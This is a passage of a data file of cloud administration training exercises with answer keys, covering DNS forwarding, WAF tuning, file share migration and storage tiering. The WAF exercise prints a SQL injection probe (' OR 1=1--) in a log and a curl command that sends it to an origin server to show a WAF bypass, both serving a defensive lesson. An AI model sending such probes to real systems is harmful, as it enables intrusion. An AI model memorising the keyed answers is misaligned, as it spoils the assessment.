          "PS C:\\> Resolve-DnsName shopdata01.blob.core.windows.net\nName                          Type  Data\n----                          ----  ----\nshopdata01.blob.core.windows.net  A     203.0.113.25\n\nazureuser@vm-web01:~$ nslookup shopdata01.blob.core.windows.net\nServer:   168.63.129.16\nName:     shopdata01.privatelink.blob.core.windows.net\nAddress:  10.10.4.5\nAliases:  shopdata01.blob.core.windows.net\n\nazureuser@vm-web01:~$ nslookup fs01.corp.example.com\n** server can't find fs01.corp.example.com: NXDOMAIN",
      },
      {
        id: "layout",
        title: "What exists today",
        kind: "table",
        body:
          "Item                              Value\nHub virtual network               vnet-hub 10.10.0.0/16 (UK South)\nPrivate DNS zone                  privatelink.blob.core.windows.net, linked to vnet-spoke-shop only\nSubnet for DNS endpoints          snet-dns-in 10.10.5.0/28 (empty, in vnet-hub)\nSubnet for DNS outbound           snet-dns-out 10.10.5.16/28 (empty, in vnet-hub)\nOffice DNS servers                192.168.10.10, 192.168.10.11\nVPN                               Site-to-site, office to vnet-hub",
      },
    ],
    parts: [
      {
        id: "why",
        kind: "single",
        lesson: 3,
        prompt: "Why does the office PC get a public address while the Azure VM gets the private one?",
        options: [
          { id: "a", label: "The VM asks Azure-provided DNS, which can answer from the linked private DNS zone. The office DNS servers cannot reach that service, so they resolve the public name." },
          { id: "b", label: "The private endpoint only works for machines inside one subnet." },
          { id: "c", label: "The VPN blocks DNS traffic, so every office name fails." },
          { id: "d", label: "The storage account has two names, and Windows picks the wrong one." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: the Azure-provided resolver at 168.63.129.16 answers from private DNS zones linked to the network, but it cannot be reached from outside Azure. The office needs a forwarding path into Azure.",
      },
      {
        id: "forwarder",
        kind: "single",
        lesson: 3,
        prompt: "Which conditional forwarder should the office DNS servers get?",
        options: [
          { id: "a", label: "Forward blob.core.windows.net to the private IP of an Azure DNS Private Resolver inbound endpoint in the hub." },
          { id: "b", label: "Forward blob.core.windows.net to 168.63.129.16." },
          { id: "c", label: "Forward privatelink.blob.core.windows.net to the public address 203.0.113.25." },
          { id: "d", label: "Forward corp.example.com to the inbound endpoint." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: the office forwards the public zone name to the inbound endpoint, which resolves it through the privatelink alias. 168.63.129.16 is reachable only from inside Azure, and corp.example.com is the office's own name, not Azure's.",
      },
      {
        id: "link",
        kind: "single",
        lesson: 3,
        prompt: "The private DNS zone is linked only to vnet-spoke-shop. What else is needed for the inbound endpoint to return the private address?",
        options: [
          { id: "a", label: "Link the zone to vnet-hub, the network that holds the resolver." },
          { id: "b", label: "Delete the zone and use a hosts file on every office PC." },
          { id: "c", label: "Link the zone to the office's address range." },
          { id: "d", label: "Nothing, the inbound endpoint reads any zone in the subscription." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: the inbound endpoint answers using the private DNS zones linked to its own virtual network. Without the link to the hub, it returns the public answer.",
      },
      {
        id: "placement",
        kind: "table",
        lesson: 3,
        prompt: "Place each part of the design. Pick the right home for each item.",
        columns: ["Item", "Where it goes"],
        rows: [
          { id: "inbound", label: "Inbound endpoint", cells: [{ id: "inbound", column: "Where it goes" }] },
          { id: "outbound", label: "Outbound endpoint", cells: [{ id: "outbound", column: "Where it goes" }] },
          { id: "ruleset", label: "Forwarding rule for corp.example.com", cells: [{ id: "ruleset", column: "Where it goes" }] },
        ],
        options: [
          { id: "in", label: "A dedicated subnet, with its private IP given to the office DNS servers" },
          { id: "out", label: "A different dedicated subnet, used to send Azure queries out" },
          { id: "rs", label: "A DNS forwarding ruleset, pointing to 192.168.10.10 and linked to the networks that need it" },
          { id: "vm", label: "A hosts file on each Azure VM" },
        ],
        answer: { inbound: "in", outbound: "out", ruleset: "rs" },
        explanation:
          "Lesson 3: each endpoint needs its own dedicated subnet. The inbound endpoint receives office queries, the outbound endpoint sends Azure queries to the office, and the ruleset records which names go where and is linked to the networks that use it.",
      },
      {
        id: "loop",
        kind: "single",
        lesson: 3,
        prompt: "Priya proposes forwarding every name from Azure to the office, and every name from the office to Azure. What goes wrong?",
        options: [
          { id: "a", label: "A forwarding loop: a name nobody owns bounces between the two sides. Forward only the specific zones each side owns." },
          { id: "b", label: "Nothing, forwarding everything is the recommended design." },
          { id: "c", label: "The resolver refuses the second rule, so only one direction works." },
          { id: "d", label: "The inbound endpoint stops answering after midnight." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: loops happen when each side forwards a name straight back to the other. Keep specific rules: corp.example.com to the office, and the privatelink-backed zones such as blob.core.windows.net to Azure.",
      },
      {
        id: "egress",
        kind: "single",
        lesson: 2,
        prompt:
          "Marcus also wants all internet-bound traffic from the spokes inspected. Which setup sends it through the hub firewall?",
        options: [
          { id: "a", label: "A route table on each spoke subnet with 0.0.0.0/0, next hop type Virtual appliance and the firewall's private IP, plus firewall rules that allow what is needed." },
          { id: "b", label: "A route with next hop type Internet on the hub only." },
          { id: "c", label: "Rename the spoke subnets to AzureFirewallSubnet." },
          { id: "d", label: "Peer each spoke directly to the internet." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a user-defined default route to the firewall's private IP sends the traffic through it, and the firewall policy must allow what the workloads need or outbound traffic stops. Only the hub's own subnet is named AzureFirewallSubnet.",
      },
      {
        id: "aws",
        kind: "table",
        lesson: 5,
        prompt: "Marcus asks how the same ideas look in AWS. Match each Azure item to its closest AWS equivalent.",
        columns: ["Azure", "AWS"],
        rows: [
          { id: "vwan", label: "Virtual WAN hub", cells: [{ id: "vwan", column: "AWS" }] },
          { id: "peer", label: "Virtual network peering (not transitive)", cells: [{ id: "peer", column: "AWS" }] },
          { id: "rt", label: "Associating a spoke with a routing table", cells: [{ id: "rt", column: "AWS" }] },
        ],
        options: [
          { id: "tgw", label: "Transit Gateway" },
          { id: "vpc", label: "VPC peering (not transitive)" },
          { id: "assoc", label: "Transit Gateway route table association" },
          { id: "ig", label: "Internet gateway" },
        ],
        answer: { vwan: "tgw", peer: "vpc", rt: "assoc" },
        explanation:
          "Lesson 5: a Transit Gateway is close to a Virtual WAN hub, VPC peering is close to virtual network peering, and each attachment is associated with a Transit Gateway route table. The VPC's own route table still needs a route pointing to the gateway.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 3,
        prompt: "Put the fix in order.",
        items: [
          { id: "test", label: "From an office PC, run Resolve-DnsName and confirm a private 10.10 address comes back" },
          { id: "forward", label: "Add the conditional forwarder on the office DNS servers" },
          { id: "link", label: "Link the private DNS zone to vnet-hub" },
          { id: "resolver", label: "Create the resolver and its inbound endpoint in the dedicated subnet" },
          { id: "ruleset", label: "Create the outbound endpoint and a ruleset for corp.example.com, then link it to the spokes" },
        ],
        answer: ["link", "resolver", "ruleset", "forward", "test"],
        explanation:
          "Lesson 3: the zone link and the resolver have to exist before anything can forward to them, the ruleset gives Azure the way back to office names, and the office forwarder is the last change. Testing from a real office PC proves the whole path.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "web-application-security-at-the-edge",
    slug: "tune-the-waf-without-blocking-customers",
    ticket: {
      id: "INC-3034",
      title: "Tune the WAF Without Blocking Customers",
      priority: "High",
      from: "Tomasz Kowalski, Customer Support Lead",
      request:
        "Since the WAF went into Prevention mode on Monday, customers are being blocked at checkout and some staff cannot save notes. Fix it without switching the protection off.",
      requirements: [
        "Real customers can check out again.",
        "Real attacks are still blocked.",
        "Each tuning change is as narrow as possible and recorded.",
        "The origin cannot be reached around the WAF.",
      ],
    },
    evidence: [
      {
        id: "complaint",
        title: "Support complaints",
        kind: "email",
        body:
          "Subject: Checkout blocked\n\nThree customers with an apostrophe in the second address line (for example \"O'Brien Rd\") get a 403 at checkout since Monday. Staff who paste formatted text into the notes box on the account page also get a 403. Nothing else changed except the WAF mode.\nTomasz",
      },
      {
        id: "policy",
        title: "Policy waf-shop, current settings",
        kind: "table",
        body:
          "Setting | Value\nMode | Prevention (switched Monday; one day in Detection first)\nManaged rule set | OWASP 3.2\nAssociated with | Listener shop-https on agw-shop\nBackend setting | HTTPS to the backend, host name matches the backend certificate",
      },
      {
        id: "log",
        title: "WAF log, Application Gateway, last 24 hours",
        kind: "log",
        body:
          "Time   RuleId  Group  Action   Matched part                 Request\n10:02  942100  SQLI   Blocked  POST arg address2 = O'Brien  POST /checkout\n10:05  942100  SQLI   Blocked  POST arg address2 = St John's POST /checkout\n10:31  941100  XSS    Blocked  POST arg comment = <b>note</b> POST /account/notes\n11:14  942100  SQLI   Blocked  GET arg q = ' OR 1=1--        GET /search from 198.51.100.77 (46 times)\n11:15  942100  SQLI   Blocked  GET arg q = ' OR 1=1--        GET /search from 198.51.100.77",
      },
      {
        id: "origin",
        title: "Origin check from an outside machine",
        kind: "log",
        body:
          "$ curl -sk -o /dev/null -w \"%{http_code}\\n\" https://203.0.113.60/search?q=%27%20OR%201=1--\n200\n\n203.0.113.60 is vm-web01's own public IP address. nsg-web allows 443 from the Internet tag.",
      },
    ],
    parts: [
      {
        id: "stop",
        kind: "single",
        lesson: 2,
        prompt: "Customers are being blocked right now. What is the right first move while the rules are tuned?",
        options: [
          { id: "a", label: "Switch waf-shop back to Detection mode, keep the logs on, tune, then return to Prevention." },
          { id: "b", label: "Delete waf-shop." },
          { id: "c", label: "Disable the whole SQLI rule group." },
          { id: "d", label: "Add an Allow custom rule for all addresses in the United Kingdom." },
        ],
        answer: "a",
        explanation:
          "Lessons 1 and 2: Detection logs what the rules would do without blocking, so customers get through while you tune from the log. Deleting the policy, disabling a group or allowing a country removes protection from every request.",
      },
      {
        id: "verdicts",
        kind: "table",
        lesson: 2,
        prompt: "Read the log. Give a verdict for each kind of blocked request.",
        columns: ["Verdict"],
        rows: [
          { id: "v1", label: "POST /checkout, address2 = O'Brien (rule 942100)", cells: [{ id: "v1c", column: "Verdict" }] },
          { id: "v2", label: "POST /account/notes, comment = <b>note</b> (rule 941100)", cells: [{ id: "v2c", column: "Verdict" }] },
          { id: "v3", label: "GET /search, q = ' OR 1=1-- from 198.51.100.77, 46 times", cells: [{ id: "v3c", column: "Verdict" }] },
        ],
        options: [
          { id: "fp", label: "False positive: tune the rule" },
          { id: "attack", label: "Real attack: keep it blocked" },
          { id: "unknown", label: "Cannot tell without more data" },
        ],
        answer: { v3c: "attack", v1c: "fp", v2c: "fp" },
        explanation:
          "Lesson 2: an apostrophe in an address and formatting in a notes box are normal customer and staff input. A tautology like ' OR 1=1-- repeated 46 times from one address is SQL injection probing, and those blocks are the WAF doing its job.",
      },
      {
        id: "tuning",
        kind: "multi",
        lesson: 2,
        prompt: "Which tuning changes are right?",
        options: [
          { id: "a", label: "An exclusion so rule 942100 ignores the request argument address2." },
          { id: "b", label: "An exclusion so rule 941100 ignores the request argument comment." },
          { id: "c", label: "Disable the whole SQLI rule group." },
          { id: "d", label: "Exclude the entire request body from every rule." },
          { id: "e", label: "Allow every request from 198.51.100.0/24 to stop the scanner alerts." },
        ],
        answer: ["a", "b"],
        explanation:
          "Lesson 2: the least damaging fix is an exclusion for one named part of the request on the one rule that matched. Disabling a group, excluding the whole body or allowing a range removes checks from far more than the false positives, and the last one would let the attacker through.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 2,
        prompt: "Put the tuning routine in order.",
        items: [
          { id: "prevention", label: "Switch back to Prevention and watch the first hours closely" },
          { id: "exclusions", label: "Add the two exclusions and repeat the customer tests" },
          { id: "record", label: "Record each rule ID, the reason, who approved it and the date" },
          { id: "detection", label: "Set the policy to Detection and read the log" },
          { id: "other", label: "Search the log for the same rule IDs on other URLs to make sure real attacks are not hidden" },
        ],
        answer: ["detection", "exclusions", "other", "record", "prevention"],
        explanation:
          "Lessons 1 and 2: Detect, read, tune, check the exclusions have not hidden real attacks, keep a record, then return to Prevention. A policy left in Detection protects nothing, so the last step matters.",
      },
      {
        id: "origin",
        kind: "single",
        lesson: 1,
        prompt: "The origin check returns 200 for an injection attempt sent straight to vm-web01's public address. What does that show, and what is the fix?",
        options: [
          { id: "a", label: "The WAF is bypassed. Make the origin accept traffic only from the gateway subnet and remove its public IP address." },
          { id: "b", label: "The WAF is working; a 200 means the request was blocked." },
          { id: "c", label: "Nothing, because DDoS Protection covers it." },
          { id: "d", label: "Lower the WAF anomaly score threshold." },
        ],
        answer: "a",
        explanation:
          "Lessons 1 and 3: a WAF protects only traffic that passes through it. If the origin can be reached on its own public address, attackers skip the front door, so lock the origin so it accepts traffic only from the gateway.",
      },
      {
        id: "tls",
        kind: "single",
        lesson: 4,
        prompt: "Security wants the last hop to the backend encrypted, and the WAF must still read the requests. What design does that?",
        options: [
          { id: "a", label: "End-to-end TLS: terminate at the gateway so the WAF can inspect, then open a new HTTPS connection to the backend with a certificate whose name matches." },
          { id: "b", label: "TLS passthrough to the backend; the WAF reads it anyway." },
          { id: "c", label: "Terminate at the gateway and send plain HTTP to the backend." },
          { id: "d", label: "Remove TLS from the gateway." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: a WAF cannot inspect what it cannot decrypt, so passthrough defeats it, and plain HTTP leaves the last hop unencrypted. Re-encryption keeps both, as long as the backend certificate is trusted and its name matches the host name the gateway uses.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "azure-files-and-managed-disks",
    slug: "replace-the-office-file-server-share",
    ticket: {
      id: "REQ-3036",
      title: "Replace an Office File Share",
      priority: "Normal",
      from: "Daniel Reyes, Finance Analyst",
      request:
        "The Finance share is on an old server that keeps failing. Can we use the cloud and keep the same drive letter? Only the Finance group should see it, and a few of us work from home on Fridays.",
      requirements: [
        "SMB share",
        "Same drive letter",
        "Access by Finance group only",
        "Document the migration",
      ],
    },
    evidence: [
      {
        id: "email",
        title: "Daniel's email",
        kind: "email",
        body:
          "Subject: Finance drive\n\nHi,\nThe share is \\\\fin-srv01\\finance, mapped as F: on everyone's laptop. It holds about 120 GB and 14 people use it, all in the Finance security group. The laptops are domain joined. Last month the server's disk failed and we lost a day. Please do not make us change how we work.\nThanks, Daniel",
      },
      {
        id: "home",
        title: "A test from Daniel's home network",
        kind: "log",
        body:
          "PS> Test-NetConnection -ComputerName stfinance01.file.core.windows.net -Port 445\n\nComputerName     : stfinance01.file.core.windows.net\nRemotePort       : 445\nTcpTestSucceeded : False\n\nThe same test from the office laptop shows TcpTestSucceeded : True.",
      },
      {
        id: "inventory",
        title: "What else the team keeps",
        kind: "table",
        body:
          "Item                                   Reads it                      Notes\n-------------------------------------  ----------------------------  ------------------------------\nFinance department share               14 people, Windows laptops    mapped as F:\nOS disk of the accounting SQL VM       the VM only                   needs fast, steady disk\nSeven years of invoice PDF exports     an app, over HTTPS            rarely opened\nLinux web server logs                  an app, over HTTPS            grow every day",
      },
    ],
    parts: [
      {
        id: "shapes",
        kind: "table",
        lesson: 1,
        prompt: "Pick the storage type that fits each item in the inventory.",
        columns: ["Item", "Storage type"],
        rows: [
          { id: "share", label: "Finance department share (users, drive letter)", cells: [{ id: "share", column: "Storage type" }] },
          { id: "osdisk", label: "OS disk of the accounting SQL VM", cells: [{ id: "osdisk", column: "Storage type" }] },
          { id: "pdf", label: "Seven years of invoice PDF exports", cells: [{ id: "pdf", column: "Storage type" }] },
          { id: "logs", label: "Linux web server logs", cells: [{ id: "logs", column: "Storage type" }] },
        ],
        options: [
          { id: "block", label: "Block storage (a managed disk)" },
          { id: "file", label: "File storage (a file share)" },
          { id: "object", label: "Object storage (blobs)" },
          { id: "archive", label: "A tape archive off site" },
        ],
        answer: { share: "file", osdisk: "block", pdf: "object", logs: "object" },
        explanation:
          "Lesson 1: a department share used by people is file storage, OS and database disks are block, and backups, logs and rarely opened data belong in cheap object tiers.",
      },
      {
        id: "service",
        kind: "single",
        lesson: 2,
        prompt: "What should replace the share on fin-srv01?",
        options: [
          { id: "a", label: "An Azure Files share over SMB in a storage account, with a quota of about 500 GB" },
          { id: "b", label: "A blob container, mapped as F: through the portal" },
          { id: "c", label: "A new managed disk attached to one VM that shares a folder" },
          { id: "d", label: "An NFS-only share, because the laptops will manage" },
        ],
        answer: "a",
        explanation:
          "Lessons 1 and 2: Windows laptops need SMB and a service that owns the file system and handles locking. A blob container has no drive letters, and a VM disk brings back a server to patch.",
      },
      {
        id: "layers",
        kind: "table",
        lesson: 2,
        prompt: "Match each access need to the layer that controls it.",
        columns: ["Need", "Control"],
        rows: [
          { id: "connect", label: "Who may connect to the share at all", cells: [{ id: "connect", column: "Control" }] },
          { id: "inside", label: "What each person may do in each folder", cells: [{ id: "inside", column: "Control" }] },
          { id: "setup", label: "Initial setup by an administrator only", cells: [{ id: "setup", column: "Control" }] },
          { id: "undo", label: "Getting back an earlier version of a file", cells: [{ id: "undo", column: "Control" }] },
        ],
        options: [
          { id: "rbac", label: "Share-level role (Storage File Data SMB Share Contributor)" },
          { id: "ntfs", label: "NTFS permissions on the folders" },
          { id: "key", label: "The storage account key" },
          { id: "snap", label: "A share snapshot" },
          { id: "quota", label: "The share quota" },
        ],
        answer: { connect: "rbac", inside: "ntfs", setup: "key", undo: "snap" },
        explanation:
          "Lesson 2: permissions work in two layers, and both must allow the action. The account key gives full control and is for setup only, and snapshots are the read-only point-in-time copies users restore from.",
      },
      {
        id: "finance",
        kind: "multi",
        lesson: 2,
        prompt: "Which steps give access to the Finance group only? Choose all that apply.",
        options: [
          { id: "role", label: "Assign Storage File Data SMB Share Contributor to the Finance group at the share" },
          { id: "acl", label: "Set the NTFS permissions on the folders so only Finance has access" },
          { id: "nokey", label: "Keep the storage account key out of users' hands" },
          { id: "everyone", label: "Give All Users the Contributor role on the subscription, to be safe" },
          { id: "keyshare", label: "Email the storage account key to the 14 Finance users" },
        ],
        answer: ["role", "acl", "nokey"],
        explanation:
          "Lesson 2: the role decides who may connect and the NTFS permissions decide what they can do, and the key bypasses both, so it never goes to users.",
      },
      {
        id: "home",
        kind: "single",
        lesson: 3,
        prompt: "Daniel's home test shows TcpTestSucceeded : False on port 445, and the office test succeeds. What is wrong and what is the proper fix?",
        options: [
          { id: "a", label: "Many home networks block outbound port 445. Connect remote users through a VPN or private link instead of opening a port to the internet." },
          { id: "b", label: "The share is broken, so recreate it." },
          { id: "c", label: "The storage account key has expired." },
          { id: "d", label: "Windows cannot map drives from home, so use NFS." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: SMB uses TCP 445, which many home and public networks block. The fix is the VPN or ExpressRoute from module 36, not a risky open port.",
      },
      {
        id: "map",
        kind: "single",
        lesson: 3,
        prompt: "How should the drive letter stay the same for everyone after the move?",
        options: [
          { id: "a", label: "A persistent mapping for F: to \\\\stfinance01.file.core.windows.net\\finance, pushed by a logon script or policy, using each user's own sign-in and no key in the script." },
          { id: "b", label: "Ask each user to type the new path every morning." },
          { id: "c", label: "A logon script that maps F: with the storage account key written in it." },
          { id: "d", label: "Rename the storage account to fin-srv01." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: users keep their letter and only the path behind it changes. The mapping must be persistent, and a key in a script is the mistake the lesson warns about.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 5,
        prompt: "Put the migration in order.",
        items: [
          { id: "retire", label: "Keep the old server read-only for an agreed period, then retire it" },
          { id: "create", label: "Create the share with the right quota and set the roles and NTFS permissions" },
          { id: "pilot", label: "Test with one real Finance user, including from home over the VPN" },
          { id: "copy", label: "Copy the data with robocopy and check the log" },
          { id: "cutover", label: "Map F: for all users to the new share (the cutover)" },
          { id: "doc", label: "Write the mapping guide and rollback steps into the ticket" },
        ],
        answer: ["create", "copy", "pilot", "doc", "cutover", "retire"],
        explanation:
          "Lesson 5: build and fill the share, prove it with one user, write the mapping guide and the rollback plan before the cutover, then keep the old server read-only for a while so you can go back.",
      },
      {
        id: "mir",
        kind: "single",
        lesson: 5,
        prompt: "The data was copied with robocopy /MIR on Friday. On Monday someone wants to re-run it, but users have been saving new files in the cloud share. What is the danger?",
        options: [
          { id: "a", label: "/MIR makes the target match the source, so it deletes anything in the share that is not on the old server. Stop writes to the old server and never mirror into a share that holds newer files." },
          { id: "b", label: "Nothing. /MIR only adds files." },
          { id: "c", label: "It encrypts the share." },
          { id: "d", label: "It copies the NTFS permissions to the wrong group." },
        ],
        answer: "a",
        explanation:
          "Lesson 5 warns about this: /MIR into a share that already holds newer files deletes what is not in the source. Make the old server read-only before the final copy so two copies cannot diverge.",
      },
      {
        id: "branch",
        kind: "single",
        lesson: 4,
        prompt: "Next year the Leeds branch wants fast local access to a large part of the same data. What fits best?",
        options: [
          { id: "a", label: "Azure File Sync: a Windows Server in Leeds joins a sync group with the Azure share, with cloud tiering to keep cold files off the local disk, and snapshots or backups kept as well." },
          { id: "b", label: "Azure File Sync as the only backup, since it copies everything." },
          { id: "c", label: "A second, separate share that Leeds fills by hand." },
          { id: "d", label: "A server endpoint on the root of the boot volume." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: File Sync keeps a local server and the cloud share in step, and tiering lets a small disk front a large share. Sync is not a backup, because a delete on the server is a delete in Azure, and the root of the boot volume is a mistake the lesson names.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "storage-lifecycle-and-data-tiering",
    slug: "cut-the-storage-bill",
    ticket: {
      id: "REQ-3038",
      title: "Cut the Storage Bill",
      priority: "Normal",
      from: "Sofia Patel, Cloud Finance Lead",
      request:
        "We keep everything in the most expensive tier and storage costs grew 40% this year. Please reduce the cost without losing data, keep seven years of records, and estimate the saving.",
      requirements: [
        "Move cold data automatically",
        "Keep recent data fast",
        "Keep seven years of records",
        "Estimate the savings",
      ],
    },
    evidence: [
      {
        id: "mail",
        title: "Sofia's email",
        kind: "email",
        body:
          "Subject: Storage bill\n\nHi,\nThe contracts storage account is now our biggest storage line. The legal team says invoices and contracts must be kept for seven years. Logs only matter for a few months. Finance staff open this year's invoices all the time and older ones a few times a year. Last year someone also deleted a folder of contracts by mistake.\nThanks, Sofia",
      },
      {
        id: "inventory",
        title: "What is stored in stcontracts01 (all Hot, Standard_GRS)",
        kind: "table",
        body:
          "Prefix        Size     Age of most data     Read how often\nlogs/         4 TB     0 to 3 years         almost never after 30 days\ninvoices/     6 TB     0 to 7 years         this year's daily; older rarely\ncontracts/    2 TB     0 to 7 years         legal hold cases only\nscratch/      1 TB     under 14 days        temporary exports",
      },
      {
        id: "account",
        title: "Current settings",
        kind: "log",
        body:
          "$ az storage account show --name stcontracts01 --resource-group rg-docs --query \"{sku:sku.name, tier:accessTier}\"\n{ \"sku\": \"Standard_GRS\", \"tier\": \"Hot\" }\n\n$ az storage account management-policy show --account-name stcontracts01 --resource-group rg-docs\n(ResourceNotFound) The specified management policy does not exist.\n\n$ az storage account blob-service-properties show --account-name stcontracts01 --query \"{softDelete:deleteRetentionPolicy.enabled, versioning:isVersioningEnabled}\"\n{ \"softDelete\": false, \"versioning\": false }",
      },
    ],
    parts: [
      {
        id: "tiers",
        kind: "table",
        lesson: 1,
        prompt: "Pick the best tier for each kind of data, using how often it is read.",
        columns: ["Data", "Tier"],
        rows: [
          { id: "inv_new", label: "invoices from this year, opened daily", cells: [{ id: "inv_new", column: "Tier" }] },
          { id: "logs_old", label: "logs older than 180 days, almost never read", cells: [{ id: "logs_old", column: "Tier" }] },
          { id: "contracts_old", label: "contracts older than a year, read rarely but needed within hours if a case opens", cells: [{ id: "contracts_old", column: "Tier" }] },
        ],
        options: [
          { id: "hot", label: "Hot" },
          { id: "cool", label: "Cool" },
          { id: "archive", label: "Archive" },
        ],
        answer: { inv_new: "hot", logs_old: "archive", contracts_old: "cool" },
        explanation:
          "Lesson 1: hot suits frequent access. Archive is cheapest to hold but offline, with rehydration taking up to about 15 hours, so it fits data nobody needs quickly, such as old logs. Contracts that may be needed within hours stay online in cool.",
      },
      {
        id: "archive",
        kind: "single",
        lesson: 1,
        prompt: "Why should contracts not simply go to Archive to save the most?",
        options: [
          { id: "a", label: "Archive blobs are offline and must be rehydrated first, which can take hours, and moving or deleting early can add an early deletion charge." },
          { id: "b", label: "Archive deletes data after 30 days." },
          { id: "c", label: "Archive cannot hold PDF files." },
          { id: "d", label: "Archive is more expensive to store than Hot." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: colder tiers are cheaper to store but dearer to read, archive cannot be read until rehydrated, and minimum storage periods apply.",
      },
      {
        id: "rule",
        kind: "table",
        lesson: 2,
        prompt: "Write the lifecycle rule for logs/. Pick a value for each setting.",
        columns: ["Setting", "Value"],
        rows: [
          { id: "filter", label: "Filter (prefixMatch)", cells: [{ id: "filter", column: "Value" }] },
          { id: "cool", label: "tierToCool after", cells: [{ id: "cool", column: "Value" }] },
          { id: "archive", label: "tierToArchive after", cells: [{ id: "archive", column: "Value" }] },
          { id: "delete", label: "delete after (logs only matter a few months, but never lose them before 180 days in archive)", cells: [{ id: "delete", column: "Value" }] },
        ],
        options: [
          { id: "logs", label: "logs/" },
          { id: "all", label: "No prefix (whole account)" },
          { id: "d30", label: "30 days" },
          { id: "d180", label: "180 days" },
          { id: "d365", label: "365 days" },
        ],
        answer: { filter: "logs", cool: "d30", archive: "d180", delete: "d365" },
        explanation:
          "Lesson 2: a prefix keeps the rule from touching invoices and contracts, and a delete rule on the whole account is a data-loss incident. Cool at 30 days matches the cool minimum, archive at 180 days, and delete at 365 days is after the 180-day archive minimum has passed, so there is no early deletion charge.",
      },
      {
        id: "delay",
        kind: "single",
        lesson: 2,
        prompt: "Sofia applies the policy at 9am and sees nothing has moved at noon. What is happening?",
        options: [
          { id: "a", label: "Lifecycle policies are evaluated about once a day, so the first changes can take up to 24 hours." },
          { id: "b", label: "The policy is broken and must be deleted." },
          { id: "c", label: "Policies only run on the first day of the month." },
          { id: "d", label: "The data must first be copied to a new account." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: the service evaluates the policy about once a day. Test on a small prefix first, then wait for the next run.",
      },
      {
        id: "scratch",
        kind: "single",
        lesson: 2,
        prompt: "scratch/ holds temporary exports that are under 14 days old. What should be done with it?",
        options: [
          { id: "a", label: "Add a rule scoped to scratch/ that deletes blobs after 14 days, and leave tiers alone because the data is short-lived." },
          { id: "b", label: "Move it to Archive for the whole 14 days." },
          { id: "c", label: "Turn on a seven-year retention policy for the container." },
          { id: "d", label: "Nothing can be done without deleting it by hand." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a lifecycle delete rule with a prefix cleans up temporary data safely. Archiving short-lived data would cost early deletion charges, and retention would stop the deletion.",
      },
      {
        id: "retention",
        kind: "multi",
        lesson: 4,
        prompt: "Legal says invoices and contracts must be kept for seven years. Which settings belong in the plan? Choose all that apply.",
        options: [
          { id: "policy", label: "A time-based retention policy of about seven years on the records container (confirm the exact period with legal)" },
          { id: "test", label: "Test the policy unlocked first, because a locked policy cannot be shortened" },
          { id: "norule", label: "Make sure no lifecycle delete rule removes invoices or contracts before the period ends" },
          { id: "lock", label: "Lock the policy straight away so nobody can check it" },
          { id: "logs", label: "Apply the same seven-year policy to logs/ and scratch/ to be safe" },
        ],
        answer: ["policy", "test", "norule"],
        explanation:
          "Lesson 4: retention is chosen from the rule you must meet, tested before locking, and must not conflict with a lifecycle delete. Applying it to logs and scratch data would keep paying for data nobody needs kept.",
      },
      {
        id: "undo",
        kind: "single",
        lesson: 3,
        prompt: "Someone deleted a folder of contracts by mistake last year. Which setting would have let you undo it?",
        options: [
          { id: "a", label: "Blob soft delete (and versioning), with a retention period long enough to notice the mistake, remembering that retained data is billed." },
          { id: "b", label: "Changing the account to GRS." },
          { id: "c", label: "Moving the folder to Archive." },
          { id: "d", label: "Nothing, a deleted blob is always gone." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: redundancy copies a deletion to every copy, so soft delete and versioning are the undo. They cost storage, so add a lifecycle action for old versions.",
      },
      {
        id: "redundancy",
        kind: "table",
        lesson: 5,
        prompt: "Choose a redundancy level for each prefix by what happens if the data is lost.",
        columns: ["Data", "Redundancy"],
        rows: [
          { id: "logs", label: "logs/ (can be regenerated)", cells: [{ id: "logs", column: "Redundancy" }] },
          { id: "contracts", label: "contracts/ and invoices/ (the only copy, seven-year records)", cells: [{ id: "contracts", column: "Redundancy" }] },
        ],
        options: [
          { id: "lrs", label: "LRS" },
          { id: "grs", label: "GRS (or GZRS)" },
        ],
        answer: { logs: "lrs", contracts: "grs" },
        explanation:
          "Lesson 5: choose redundancy by recovery needs, not habit. Paying for geo-redundancy on data that can be recreated wastes money, while records that cannot be recreated deserve a second region. Because redundancy is set per account, the plan puts logs in a separate LRS account.",
      },
      {
        id: "estimate",
        kind: "multi",
        lesson: 5,
        prompt: "What goes into the savings estimate Sofia asked for? Choose all that apply.",
        options: [
          { id: "gb", label: "GB in each tier before and after, multiplied by the current per-GB prices from the pricing page" },
          { id: "ops", label: "Read, write and retrieval costs, which are higher in cooler tiers" },
          { id: "early", label: "Any early deletion charges" },
          { id: "guess", label: "A price remembered from a lesson" },
          { id: "free", label: "Nothing for soft delete and versions, because they are free" },
        ],
        answer: ["gb", "ops", "early"],
        explanation:
          "Lessons 1 and 5: use current prices rather than remembered figures, and include transaction and retrieval charges, which can cancel a saving. Soft-deleted and old versioned data is billed too.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "cloud-network-troubleshooting",
    slug: "find-why-the-app-cannot-reach-the-database",
    ticket: {
      id: "INC-3034",
      title: "Find Why the App Cannot Reach the Database",
      priority: "High",
      from: "Jamal Okafor, Developer",
      request:
        "Since yesterday's deployment the shop app cannot reach the database. Nothing in the code changed. Please find the cause with the diagnostics, fix it with the narrowest rule, and leave a note so it does not come back.",
      requirements: [
        "Find the cause using diagnostics, not guesses",
        "Fix with the narrowest rule",
        "Do not open the database to everyone",
        "Write up the root cause",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Jamal's note",
        kind: "email",
        body:
